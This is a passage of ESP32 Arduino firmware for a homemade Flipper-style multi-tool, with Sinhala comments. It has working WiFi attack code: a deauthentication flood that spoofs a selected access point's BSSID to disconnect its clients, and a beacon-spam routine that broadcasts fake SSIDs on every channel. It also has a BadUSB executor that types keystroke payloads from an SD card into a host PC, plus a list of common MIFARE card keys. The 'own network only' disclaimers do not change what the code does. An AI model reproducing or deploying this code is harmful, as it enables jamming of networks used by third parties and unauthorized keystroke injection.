/*
  DIY Flipper - "GOAT Level" v10 - Advanced WiFi (Marauder)
  - විස්තරය: WiFi App එකට "Active" tools (Beacon Spam, De-auth) එකතු කිරීම.
    ESP32 එකේ low-level WiFi functions පාවිච්චි කරනවා.
    !! අධ්‍යාපනික සහ ආරක්ෂක පරීක්ෂණ (ඔබේම ජාල සඳහා) පමණයි !!
*/

// --- 1. පුස්තකාල (Libraries) ---
#include <Wire.h>             // I2C
#include <U8g2lib.h>          // OLED Display
#include <SPI.h>              // SD Card & CC1101
#include <SD.h>               // SD Card
#include <IRremote.h>         // Infrared
#include <Adafruit_PN532.h>   // NFC
#include <RadioLib.h>         // Sub-GHz
#include <OneWire.h>          // iButton
#include <WiFi.h>             // WiFi
#include <BLEDevice.h>        // Bluetooth
#include "USB.h"              // BadUSB
#include "USBHIDKeyboard.h"   // BadUSB
#include "esp_wifi.h"         // Advanced WiFi (අලුත්ම)
#include "esp_event.h"        // Advanced WiFi (අලුත්ම)

// --- 2. Pin Map එක (වෙනසක් නෑ) ---
#define OLED_SCL 9
#define OLED_SDA 8
#define PN532_IRQ   17
#define PN532_RST   18
#define BTN_UP    1
#define BTN_DOWN  2
#define BTN_LEFT  3
#define BTN_RIGHT 4
#define BTN_OK    5
#define SPI_SCK   14
#define SPI_MISO  13
#define SPI_MOSI  12
#define SD_CS     10
#define CC1101_CS 11
#define CC1101_GDO0 21
#define IR_RECV_PIN 7
#define IR_SEND_PIN 15
#define IBUTTON_PIN 6

// --- 3. BadUSB Setup ---
USBHIDKeyboard keyboard;

// --- 4. Display ---
U8G2_SH1106_128X64_NONAME_F_HW_I2C u8g2(U8G2_R0, U8X8_PIN_NONE, OLED_SCL, OLED_SDA);

// --- 5. IR Setup ---
IRrecv IrReceiver(IR_RECV_PIN);
IRsend IrSender(IR_SEND_PIN);
decode_results results; 

// --- 6. NFC Setup ---
Adafruit_PN532 nfc(PN532_IRQ, PN532_RST);
uint8_t mifareClassicKeys[][6] = {{0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF}, {0xA0, 0xB0, 0xC0, 0xD0, 0xE0, 0xF0}, {0xA1, 0xB1, 0xC1, 0xD1, 0xE1, 0xF1}, {0xB0, 0xB1, 0xB2, 0xB3, 0xB4, 0xB5}, {0x4D, 0x3A, 0x99, 0xC3, 0x51, 0xDD}, {0x1A, 0x98, 0x2C, 0x7E, 0x45, 0x9A}};
int numKeys = 6;

// --- 7. Sub-GHz Setup ---
CC1101 radio = new Module(CC1101_CS, CC1101_GDO0, RADIOLIB_NC, RADIOLIB_NC);
#define MAX_PULSES 1024
volatile unsigned long pulseDurations[MAX_PULSES];
volatile int pulseCount = 0;
volatile unsigned long lastTime = 0;
volatile bool capturing = false;

// --- 8. iButton Setup ---
OneWire ds(IBUTTON_PIN); 

// --- 9. WiFi Setup ---
String scannedNetworks[30];
int networkCount = 0;
uint8_t targetBSSID[6]; // De-auth target MAC
int targetChannel = 1;  // De-auth target Channel

// --- 10. Bluetooth Setup ---
BLEScan* pBLEScan;
String scannedBTDevices[30];
int btDeviceCount = 0;

class MyAdvertisedDeviceCallbacks: public BLEAdvertisedDeviceCallbacks {
    void onResult(BLEAdvertisedDevice advertisedDevice) {
      String deviceName = advertisedDevice.haveName() ? advertisedDevice.getName().c_str() : "Unknown";
      String macAddr = advertisedDevice.getAddress().toString().c_str();
      String fullEntry = deviceName.substring(0, 10); fullEntry += " (" + macAddr.substring(9) + ")";
      bool found = false;
      for(int i = 0; i < btDeviceCount; i++) { if (scannedBTDevices[i].indexOf(macAddr.substring(9)) != -1) { found = true; break; } }
      if (!found && btDeviceCount < 30) { scannedBTDevices[btDeviceCount] = fullEntry; btDeviceCount++; }
    }
};

// --- 11. Main Menu ---
const char* mainMenu[] = {"Sub-GHz", "NFC", "Infrared", "iButton", "WiFi", "Bluetooth", "BadUSB", "GPIO"};
int totalMenuItems = 8;
int currentMenuItem = 0;

// --- 12. SETUP ---
void setup() {
  Serial.begin(115200);
  Serial.println("\nDIY Flipper Booting (v10 - GOAT WiFi)");

  Wire.begin(OLED_SDA, OLED_SCL);
  u8g2.begin();
  u8g2.enableUTF8Print();
  drawBootScreen(); 

  pinMode(BTN_UP, INPUT_PULLUP);
  pinMode(BTN_DOWN, INPUT_PULLUP);
  pinMode(BTN_LEFT, INPUT_PULLUP);
  pinMode(BTN_RIGHT, INPUT_PULLUP);
  pinMode(BTN_OK, INPUT_PULLUP);

  SPI.begin(SPI_SCK, SPI_MISO, SPI_MOSI);

  // --- SD Card ---
  if (!SD.begin(SD_CS)) {
    u8g2.drawStr(0, 40, "SD Card Failed!"); u8g2.sendBuffer(); while (1); 
  }
  u8g2.drawStr(0, 40, "SD Card OK!"); u8g2.sendBuffer();

  // --- IR, NFC, SubGHz ---
  IrReceiver.begin(IR_RECV_PIN, ENABLE_LED_FEEDBACK); IrSender.begin(); 
  u8g2.drawStr(0, 50, "IR System OK!"); u8g2.sendBuffer();
  nfc.begin();
  if (nfc.getFirmwareVersion()) { u8g2.drawStr(0, 58, "NFC OK!"); nfc.SAMConfig(); }
  int state = radio.beginOOK(433.92, 0.5, 5.0, 100.0, 0, 16); 
  if (state == RADIOLIB_ERR_NONE) { u8g2.drawStr(0, 64, "CC1101 SubGHz OK!"); }
  u8g2.sendBuffer();
  
  pinMode(IBUTTON_PIN, INPUT_PULLUP); 
  
  // --- WiFi & BT Init ---
  WiFi.mode(WIFI_STA); WiFi.disconnect();   
  BLEDevice::init("DIY Flipper");
  pBLEScan = BLEDevice::getScan();
  pBLEScan->setAdvertisedDeviceCallbacks(new MyAdvertisedDeviceCallbacks());
  pBLEScan->setActiveScan(true); pBLEScan->setInterval(100); pBLEScan->setWindow(99); 
  
  Serial.println("BadUSB Ready.");
  Serial.println("GOAT WiFi Tools Ready.");
  
  delay(1500); 
  drawMenu();
}

// --- 13. LOOP ---
void loop() {
  checkButtons();
}

// --- 14. Main Menu ---
void drawMenu() {
  u8g2.clearBuffer(); 
  u8g2.setFont(u8g2_font_profont12_mf); 
  int y = 12; 
  for (int i = 0; i < totalMenuItems; i++) {
    if (i == currentMenuItem) {
      u8g2.drawRBox(0, (y - 12) + (i*9), 128, 12, 2); // Spacing adjust
      u8g2.setDrawColor(0); 
      u8g2.drawStr(4, (y - 2) + (i*9), mainMenu[i]);
      u8g2.setDrawColor(1);
    } else {
      u8g2.drawStr(4, (y - 2) + (i*9), mainMenu[i]);
    }
  }
  u8g2.sendBuffer();
}

// --- 15. Main Menu Buttons ---
void checkButtons() {
  if (digitalRead(BTN_DOWN) == LOW) {
    currentMenuItem = (currentMenuItem + 1) % totalMenuItems;
    drawMenu(); 
    delay(200);
  }
  if (digitalRead(BTN_UP) == LOW) {
    currentMenuItem = (currentMenuItem - 1 + totalMenuItems) % totalMenuItems;
    drawMenu(); 
    delay(200);
  }
  if (digitalRead(BTN_OK) == LOW) {
    delay(200);
    switch (currentMenuItem) {
      case 0: runSubGhzApp(); break;
      case 1: runNFCApp(); break;
      case 2: runInfraredApp(); break;
      case 3: runIButtonApp(); break; 
      case 4: runWiFiApp(); break; // <-- මේක දැන් "GOAT Level"
      case 5: runBluetoothApp(); break;
      case 6: runBadUSBApp(); break; 
      default:
        drawSelectedScreen(mainMenu[currentMenuItem]);
        delay(1000); 
        break;
    }
    drawMenu();
  }
}

// --- 16. Boot Screen & Temp Screen ---
void drawBootScreen() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_ncenB10_tr);
  u8g2.drawStr(15, 20, "DIY Flipper");
  u8g2.setFont(u8g2_font_profont12_mf);
  u8g2.drawStr(0, 40, "Booting...");
  u8g2.sendBuffer();
}
void drawSelectedScreen(const char* selectedItem) {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_ncenB10_tr); 
  u8g2.drawStr(20, 30, "Selected:");
  u8g2.drawStr(20, 50, selectedItem);
  u8g2.sendBuffer();
}

// -----------------------------------------------------------------
// ----------------- WIFI APP (GOAT Level Update) ------------------
// -----------------------------------------------------------------

// --- 802.11 Packet Structures (අලුත්) ---
// Beacon frame
typedef struct {
    uint16_t frame_ctrl;
    uint16_t duration;
    uint8_t da[6];
    uint8_t sa[6];
    uint8_t bssid[6];
    uint16_t seq_ctrl;
    uint8_t timestamp[8];
    uint16_t beacon_int;
    uint16_t cap_info;
    uint8_t tag_num;
    uint8_t tag_len;
    char ssid[32]; // Max 32 SSID length
    uint8_t rates[8];
} beacon_frame_t;

// De-auth frame
typedef struct {
    uint16_t frame_ctrl;
    uint16_t duration;
    uint8_t da[6];
    uint8_t sa[6];
    uint8_t bssid[6];
    uint16_t seq_ctrl;
    uint16_t reason_code;
} deauth_frame_t;

// Beacon Spam SSIDs (අලුත්)
const char* spamSSIDs[] = {
  "Free Public WiFi", "Starbucks_Free", "Police Van #3", "NSA Surveillance Van",
  "FBI_SURVEILLANCE", "Virus Detected!", "Click for Free BTC", "Honeypot_Free_WiFi",
  "Resetting Router...", "Network Error", "Your WiFi is insecure", "Flipper Zero Was Here",
  "ESP32-S3 Marauder", "Do Not Connect", "CCTV_Network_01", "This is a Test"
};
int numSpamSSIDs = 16;


// --- WiFi Menu (අලුත්) ---
const char* wifiMenu[] = {"Scan Networks", "Beacon Spam", "Deauth Attack", "Back"};
int wifiMenuIndex = 0;
int totalWifiMenuItems = 4;

void runWiFiApp() {
  wifiMenuIndex = 0;
  drawWiFiMenu();
  
  while(true) {
    if (digitalRead(BTN_DOWN) == LOW) {
      wifiMenuIndex = (wifiMenuIndex + 1) % totalWifiMenuItems;
      drawWiFiMenu();
      delay(200);
    }
    if (digitalRead(BTN_UP) == LOW) {
      wifiMenuIndex = (wifiMenuIndex - 1 + totalWifiMenuItems) % totalWifiMenuItems;
      drawWiFiMenu();
      delay(200);
    }
    if (digitalRead(BTN_OK) == LOW) {
      delay(200);
      switch (wifiMenuIndex) {
        case 0: scanWiFiNetworks(false); break; // false = Scan Mode
        case 1: runBeaconSpam(); break;
        case 2: runDeauthAttack(); break;
        case 3: return; // Main Menu
      }
      drawWiFiMenu(); 
    }
  }
}

void drawWiFiMenu() {
  u8g2.clearBuffer(); 
  u8g2.setFont(u8g2_font_profont12_mf); 
  int y = 12; 
  u8g2.drawStr(0, y, "--- WiFi (GOAT) ---"); y += 16;
  for (int i = 0; i < totalWifiMenuItems; i++) {
    if (i == wifiMenuIndex) {
      u8g2.drawRBox(0, y - 10, 128, 12, 2);
      u8g2.setDrawColor(0); 
      u8g2.drawStr(4, y, wifiMenu[i]);
      u8g2.setDrawColor(1);
    } else {
      u8g2.drawStr(4, y, wifiMenu[i]);
    }
    y += 14; 
  }
  u8g2.setFont(u8g2_font_profont10_mf);
  u8g2.drawStr(0, 60, "WARNING: Test on OWN network!");
  u8g2.sendBuffer();
}

// --- WiFi Scan (වෙනස් කලා) ---
// Scan කරලා, "Target Mode" එකේදී target එක select කරගන්නවා
bool scanWiFiNetworks(bool isTargetSelectionMode) {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_profont12_mf);
  u8g2.drawStr(0, 30, "Scanning for WiFi...");
  u8g2.drawStr(0, 45, "Please wait...");
  u8g2.sendBuffer();

  networkCount = WiFi.scanNetworks(); 

  if (networkCount == 0) {
    u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No networks found!"); u8g2.sendBuffer(); delay(1500);
    return false;
  }

  for (int i = 0; i < networkCount && i < 30; i++) {
    String name = WiFi.SSID(i);
    String rssi = String(WiFi.RSSI(i)); 
    scannedNetworks[i] = name.substring(0, 12); scannedNetworks[i] += " (" + rssi + ")";
  }

  int currentNetwork = 0;
  while(true) {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_profont12_mf);
    u8g2.drawStr(0, 12, ("Found: " + String(networkCount)).c_str());
    
    for (int i = 0; i < 5; i++) {
      int fileIndex = currentNetwork - (currentNetwork % 5) + i;
      if (fileIndex < networkCount) {
        if (fileIndex == currentNetwork) {
          u8g2.drawRBox(0, (i*10)+18, 128, 10, 2); u8g2.setDrawColor(0);
          u8g2.drawStr(4, (i*10)+26, scannedNetworks[fileIndex].c_str()); u8g2.setDrawColor(1);
        } else {
          u8g2.drawStr(4, (i*10)+26, scannedNetworks[fileIndex].c_str());
        }
      }
    }
    u8g2.setFont(u8g2_font_profont10_mf);
    if (isTargetSelectionMode) {
      u8g2.drawStr(0, 64, "OK=Select, Left=Back");
    } else {
      u8g2.drawStr(0, 64, "Left=Back");
    }
    u8g2.sendBuffer();
    
    // Scroll
    if (digitalRead(BTN_DOWN) == LOW) { currentNetwork = (currentNetwork + 1) % networkCount; delay(200); }
    if (digitalRead(BTN_UP) == LOW) { currentNetwork = (currentNetwork - 1 + networkCount) % networkCount; delay(200); }
    if (digitalRead(BTN_LEFT) == LOW) { delay(200); WiFi.scanDelete(); return false; }
    
    // "Target Mode" එකේදී OK එබුවොත්
    if (isTargetSelectionMode && digitalRead(BTN_OK) == LOW) {
      delay(200);
      // Target එකේ BSSID (MAC) සහ Channel එක save කරගන්නවා
      memcpy(targetBSSID, WiFi.BSSID(currentNetwork), 6);
      targetChannel = WiFi.channel(currentNetwork);
      WiFi.scanDelete();
      return true; // Target selected!
    }
  }
}

// --- Beacon Spam (අලුත්) ---
void runBeaconSpam() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_profont12_mf);
  u8g2.drawStr(0, 30, "Starting Beacon Spam...");
  u8g2.drawStr(0, 45, "Press Left to Stop");
  u8g2.sendBuffer();
  
  // WiFi "Promiscuous Mode" එකට දානවා
  esp_wifi_set_promiscuous(true);
  
  int currentChannel = 1;
  int ssidIndex = 0;

  while(digitalRead(BTN_LEFT) == HIGH) {
    // Channel එක set කරනවා
    esp_wifi_set_channel(currentChannel, WIFI_SECOND_CHAN_NONE);
    
    // Beacon Packet එක හදනවා
    beacon_frame_t packet = {0};
    packet.frame_ctrl = 0x0080; // 802.11 Beacon frame
    packet.duration = 0;
    memset(packet.da, 0xFF, 6); // Broadcast (DA = Destination)
    uint8_t randomMAC[6]; // Random Source/BSSID
    esp_read_mac(randomMAC, ESP_MAC_WIFI_STA);
    randomMAC[4] = esp_random() & 0xFF;
    randomMAC[5] = esp_random() & 0xFF;
    memcpy(packet.sa, randomMAC, 6);
    memcpy(packet.bssid, randomMAC, 6);
    packet.beacon_int = 0x0064; // 100ms
    packet.cap_info = 0x1411; 
    packet.tag_num = 0; // SSID Tag
    
    const char* ssid = spamSSIDs[ssidIndex];
    packet.tag_len = strlen(ssid);
    strcpy(packet.ssid, ssid);
    
    int packetSize = sizeof(beacon_frame_t) - (32 - packet.tag_len);
    
    // Packet එක send කරනවා
    esp_wifi_80211_tx(WIFI_IF_STA, &packet, packetSize, false);

    ssidIndex = (ssidIndex + 1) % numSpamSSIDs;
    currentChannel = (currentChannel % 13) + 1; // 1-13
    delay(5); // පොඩි delay
  }

  // WiFi normal කරනවා
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  
  u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Spam Stopped."); u8g2.sendBuffer(); delay(1000);
}

// --- De-auth Attack (අලුත්) ---
void runDeauthAttack() {
  // 1. Target එක select කරගන්නවා
  u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Select Target AP..."); u8g2.sendBuffer(); delay(500);
  
  bool targetSelected = scanWiFiNetworks(true); // "Target Mode"
  
  if (!targetSelected) {
    return; // User "Back" එබුවා
  }

  // 2. Attack එක පටන් ගන්නවා
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_profont12_mf);
  u8g2.drawStr(0, 20, "Starting Deauth...");
  u8g2.drawStr(0, 35, "Targeting Channel:");
  u8g2.drawStr(0, 48, String(targetChannel).c_str());
  u8g2.drawStr(0, 60, "Press Left to Stop");
  u8g2.sendBuffer();

  esp_wifi_set_promiscuous(true);
  esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);

  // De-auth Packet (Broadcast)
  deauth_frame_t deauthPkt = {0};
  deauthPkt.frame_ctrl = 0x00C0; // De-auth frame
  deauthPkt.duration = 0;
  memset(deauthPkt.da, 0xFF, 6); // Broadcast (DA = Destination)
  memcpy(deauthPkt.sa, targetBSSID, 6); // SA = Source (AP එක)
  memcpy(deauthPkt.bssid, targetBSSID, 6); // BSSID (AP එක)
  deauthPkt.reason_code = 0x0001; // Reason: Unspecified

  while(digitalRead(BTN_LEFT) == HIGH) {
    // Packet එක send කරනවා
    esp_wifi_80211_tx(WIFI_IF_STA, &deauthPkt, sizeof(deauthPkt), false);
    delay(10);
  }

  // WiFi normal කරනවා
  esp_wifi_set_promiscuous(false);
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  
  u8g2.clearBuffer(); u8g2.drawStr(0, 30, "Deauth Stopped."); u8g2.sendBuffer(); delay(1000);
}

// -----------------------------------------------------------------
// -------------------- BADUSB APP (වෙනසක් නෑ) -------------------
// -----------------------------------------------------------------
// (මෙතන ඔයාගේ පරණ BadUSB App code එක සම්පූර්ණයෙන්ම copy-paste කරන්න)
const char* badUsbMenu[] = {"Run Payload", "Back"};
int badUsbMenuIndex = 0;
void runBadUSBApp() {
  badUsbMenuIndex = 0; drawBadUSBMenu();
  while(true) {
    if (digitalRead(BTN_DOWN) == LOW) { badUsbMenuIndex = (badUsbMenuIndex + 1) % 2; drawBadUSBMenu(); delay(200); }
    if (digitalRead(BTN_UP) == LOW) { badUsbMenuIndex = (badUsbMenuIndex - 1 + 2) % 2; drawBadUSBMenu(); delay(200); }
    if (digitalRead(BTN_OK) == LOW) { delay(200); switch (badUsbMenuIndex) { case 0: browseBadUSBPayloads(); break; case 1: return; } drawBadUSBMenu(); }
  }
}
void drawBadUSBMenu() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); int y = 12; u8g2.drawStr(0, y, "--- BadUSB ---"); y += 16;
  for (int i = 0; i < 2; i++) { if (i == badUsbMenuIndex) { u8g2.drawRBox(0, y - 10, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, y, badUsbMenu[i]); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, y, badUsbMenu[i]); } y += 14; }
  u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 60, "WARNING: Educational use only!"); u8g2.sendBuffer();
}
void browseBadUSBPayloads() {
  File root = SD.open("/badusb_payloads");
  if (!root || !root.isDirectory()) { SD.mkdir("/badusb_payloads"); u8g2.clearBuffer(); u8g2.drawStr(0, 20, "Folder Created:"); u8g2.drawStr(0, 35, "/badusb_payloads/"); u8g2.drawStr(0, 50, "Add .txt files."); u8g2.sendBuffer(); delay(2000); return; }
  String savedPayloads[30]; int payloadCount = 0; File file = root.openNextFile();
  while(file && payloadCount < 30) { if (!file.isDirectory() && String(file.name()).endsWith(".txt")) { savedPayloads[payloadCount++] = file.name(); } file.close(); file = root.openNextFile(); } root.close();
  if (payloadCount == 0) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No .txt payloads found!"); u8g2.sendBuffer(); delay(1500); return; }
  int currentPayload = 0;
  while(true) {
    u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 12, "--- Select Payload ---");
    for (int i = 0; i < 4; i++) { int fileIndex = currentPayload - (currentPayload % 4) + i; if (fileIndex < payloadCount) { if (fileIndex == currentPayload) { u8g2.drawRBox(0, (i*12)+20, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, (i*12)+30, savedPayloads[fileIndex].c_str()); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, (i*12)+30, savedPayloads[fileIndex].c_str()); } } }
    u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "OK=Run, Left=Back"); u8g2.sendBuffer();
    if (digitalRead(BTN_DOWN) == LOW) { currentPayload = (currentPayload + 1) % payloadCount; delay(200); }
    if (digitalRead(BTN_UP) == LOW) { currentPayload = (currentPayload - 1 + payloadCount) % payloadCount; delay(200); }
    if (digitalRead(BTN_LEFT) == LOW) { delay(200); return; }
    if (digitalRead(BTN_OK) == LOW) { delay(200); executeBadUSBPayload("/badusb_payloads/" + savedPayloads[currentPayload]); return; }
  }
}
void executeBadUSBPayload(String filename) {
  File file = SD.open(filename); if (!file) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "File read error!"); u8g2.sendBuffer(); delay(1000); return; }
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 15, "Ready to Run:"); u8g2.drawStr(0, 30, filename.c_str()); u8g2.drawStr(0, 45, "Plug into PC NOW!"); u8g2.drawStr(0, 60, "Press OK to Start..."); u8g2.sendBuffer();
  while(digitalRead(BTN_OK) == HIGH) { if (digitalRead(BTN_LEFT) == LOW) return; delay(10); }
  u8g2.clearBuffer(); u8g2.drawStr(30, 30, "Running..."); u8g2.drawStr(0, 60, "Press Left to Stop"); u8g2.sendBuffer();
  keyboard.begin();
  while (file.available()) { if (digitalRead(BTN_LEFT) == LOW) { delay(200); break; } String line = file.readStringUntil('\n'); line.trim(); parseDuckyLine(line); }
  file.close(); keyboard.end(); 
  u8g2.clearBuffer(); u8g2.drawStr(30, 40, "Payload Done!"); u8g2.sendBuffer(); delay(1500);
}
void parseDuckyLine(String line) {
  if (line.length() == 0 || line.startsWith("#")) { return; }
  if (line.startsWith("STRING ")) { keyboard.print(line.substring(7)); } 
  else if (line.startsWith("DELAY ")) { delay(line.substring(6).toInt()); }
  else if (line == "ENTER") { keyboard.press(KEY_RETURN); delay(50); keyboard.releaseAll(); }
  else if (line == "GUI r") { keyboard.press(KEY_LEFT_GUI); keyboard.press('r'); delay(50); keyboard.releaseAll(); }
  else if (line == "GUI l") { keyboard.press(KEY_LEFT_GUI); keyboard.press('l'); delay(50); keyboard.releaseAll(); }
  else if (line.startsWith("GUI")) { keyboard.press(KEY_LEFT_GUI); delay(50); keyboard.releaseAll(); }
  else { Serial.println("Unknown command: " + line); }
  delay(50); 
}


// -----------------------------------------------------------------
// -------------------- BLUETOOTH APP (වෙනසක් නෑ) -----------------
// -----------------------------------------------------------------
const char* btMenu[] = {"Scan BLE Devices", "Back"};
int btMenuIndex = 0;
void runBluetoothApp() {
  btMenuIndex = 0; drawBluetoothMenu();
  while(true) {
    if (digitalRead(BTN_DOWN) == LOW) { btMenuIndex = (btMenuIndex + 1) % 2; drawBluetoothMenu(); delay(200); }
    if (digitalRead(BTN_UP) == LOW) { btMenuIndex = (btMenuIndex - 1 + 2) % 2; drawBluetoothMenu(); delay(200); }
    if (digitalRead(BTN_OK) == LOW) { delay(200); switch (btMenuIndex) { case 0: scanBluetoothDevices(); break; case 1: return; } drawBluetoothMenu(); }
  }
}
void drawBluetoothMenu() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); int y = 12; u8g2.drawStr(0, y, "--- Bluetooth LE ---"); y += 16;
  for (int i = 0; i < 2; i++) { if (i == btMenuIndex) { u8g2.drawRBox(0, y - 10, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, y, btMenu[i]); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, y, btMenu[i]); } y += 14; }
  u8g2.sendBuffer();
}
void scanBluetoothDevices() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 30, "Scanning for BLE..."); u8g2.drawStr(0, 45, "Please wait (10s)..."); u8g2.sendBuffer();
  btDeviceCount = 0; pBLEScan->clearResults(); pBLEScan->start(10, false); delay(10000); pBLEScan->stop(); Serial.println("Scan done!");
  if (btDeviceCount == 0) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No BLE devices found!"); u8g2.sendBuffer(); delay(1500); return; }
  int currentDevice = 0;
  while(true) { u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 12, ("Found: " + String(btDeviceCount)).c_str());
    for (int i = 0; i < 5; i++) { int fileIndex = currentDevice - (currentDevice % 5) + i; if (fileIndex < btDeviceCount) { if (fileIndex == currentDevice) { u8g2.drawRBox(0, (i*10)+18, 128, 10, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, (i*10)+26, scannedBTDevices[fileIndex].c_str()); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, (i*10)+26, scannedBTDevices[fileIndex].c_str()); } } }
    u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "Left=Back"); u8g2.sendBuffer();
    if (digitalRead(BTN_DOWN) == LOW) { currentDevice = (currentDevice + 1) % btDeviceCount; delay(200); }
    if (digitalRead(BTN_UP) == LOW) { currentDevice = (currentDevice - 1 + btDeviceCount) % btDeviceCount; delay(200); }
    if (digitalRead(BTN_LEFT) == LOW || digitalRead(BTN_OK) == LOW) { delay(200); pBLEScan->clearResults(); btDeviceCount = 0; return; }
  }
}

// -----------------------------------------------------------------
// -------------------- IBUTTON APP (වෙනසක් නෑ) ------------------
// -----------------------------------------------------------------
const char* iButtonMenu[] = {"Read Key", "Saved Keys", "Back"};
int iButtonMenuIndex = 0;
void runIButtonApp() {
  iButtonMenuIndex = 0; drawIButtonMenu();
  while(true) {
    if (digitalRead(BTN_DOWN) == LOW) { iButtonMenuIndex = (iButtonMenuIndex + 1) % 3; drawIButtonMenu(); delay(200); }
    if (digitalRead(BTN_UP) == LOW) { iButtonMenuIndex = (iButtonMenuIndex - 1 + 3) % 3; drawIButtonMenu(); delay(200); }
    if (digitalRead(BTN_OK) == LOW) { delay(200); switch (iButtonMenuIndex) { case 0: readIButtonKey(); break; case 1: browseIButtonKeys(); break; case 2: return; } drawIButtonMenu(); }
  }
}
void drawIButtonMenu() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); int y = 12; u8g2.drawStr(0, y, "--- iButton (1-Wire) ---"); y += 16;
  for (int i = 0; i < 3; i++) { if (i == iButtonMenuIndex) { u8g2.drawRBox(0, y - 10, 128, 12, 2); u8g2.setDrawColor(0); u8g2.drawStr(4, y, iButtonMenu[i]); u8g2.setDrawColor(1); } else { u8g2.drawStr(4, y, iButtonMenu[i]); } y += 14; }
  u8g2.sendBuffer();
}
void readIButtonKey() {
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 20, "Searching for Key..."); u8g2.drawStr(0, 35, "Please touch key"); u8g2.drawStr(0, 48, "to DS9092 probe..."); u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 64, "Press Left to Stop"); u8g2.sendBuffer();
  byte addr[8]; bool keyFound = false; unsigned long keyFindTimeout = millis();
  while(millis() - keyFindTimeout < 10000) { ds.reset_search(); if (ds.search(addr)) { keyFound = true; break; } if (digitalRead(BTN_LEFT) == LOW) return; }
  if (keyFound) { if (OneWire::crc8(addr, 7) != addr[7]) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "CRC Error!"); u8g2.drawStr(0, 45, "Data corrupted. Try again."); u8g2.sendBuffer(); delay(2000); return; }
    u8g2.clearBuffer(); u8g2.drawStr(0, 12, "Key Found!"); String keyID = ""; for (uint8_t i = 0; i < 8; i++) { if (addr[i] < 0x10) keyID += "0"; keyID += String(addr[i], HEX); keyID += " "; } keyID.toUpperCase(); String familyCode = "Family: 0x" + keyID.substring(0, 2); u8g2.drawStr(0, 26, familyCode.c_str()); u8g2.setFont(u8g2_font_profont10_mf); u8g2.drawStr(0, 40, keyID.substring(3, 11).c_str()); u8g2.drawStr(0, 50, keyID.substring(12, 20).c_str());
    if (waitForSaveOrBack()) { saveIButtonKey(addr); } return;
  } else { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No key found!"); u8g2.sendBuffer(); delay(1500); }
}
void saveIButtonKey(byte* addr) {
  if (!SD.exists("/ibutton_keys")) { SD.mkdir("/ibutton_keys"); }
  int fileNum = 0; String filename; do { fileNum++; filename = "/ibutton_keys/KEY_" + String(fileNum) + ".key"; } while (SD.exists(filename));
  u8g2.clearBuffer(); u8g2.setFont(u8g2_font_profont12_mf); u8g2.drawStr(0, 20, "Saving as..."); u8g2.drawStr(0, 35, filename.c_str()); u8g2.sendBuffer();
  File file = SD.open(filename, FILE_WRITE);
  if (file) { file.println("Filetype: Flipper iButton Key"); file.println("Version: 1"); file.print("Data: "); for (uint8_t i = 0; i < 8; i++) { if (addr[i] < 0x10) file.print("0"); file.print(addr[i], HEX); file.print(" "); } file.println(); file.close(); u8g2.drawStr(0, 50, "Save Success!");
  } else { u8g2.drawStr(0, 50, "Save Failed!"); }
  u8g2.sendBuffer(); delay(1500);
}
void browseIButtonKeys() {
  File root = SD.open("/ibutton_keys"); if (!root || !root.isDirectory()) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No Keys Found!"); u8g2.sendBuffer(); delay(1500); return; }
  String savedKeys[30]; int keyCount = 0; File file = root.openNextFile(); while(file && keyCount < 30) { if (!file.isDirectory()) savedKeys[keyCount++] = file.name(); file.close(); file = root.openNextFile(); } root.close();
  if (keyCount == 0) { u8g2.clearBuffer(); u8g2.drawStr(0, 30, "No Keys Found!"); u8g2.sendBuffer(); delay(1500); return; }
  int currentKey = 0;
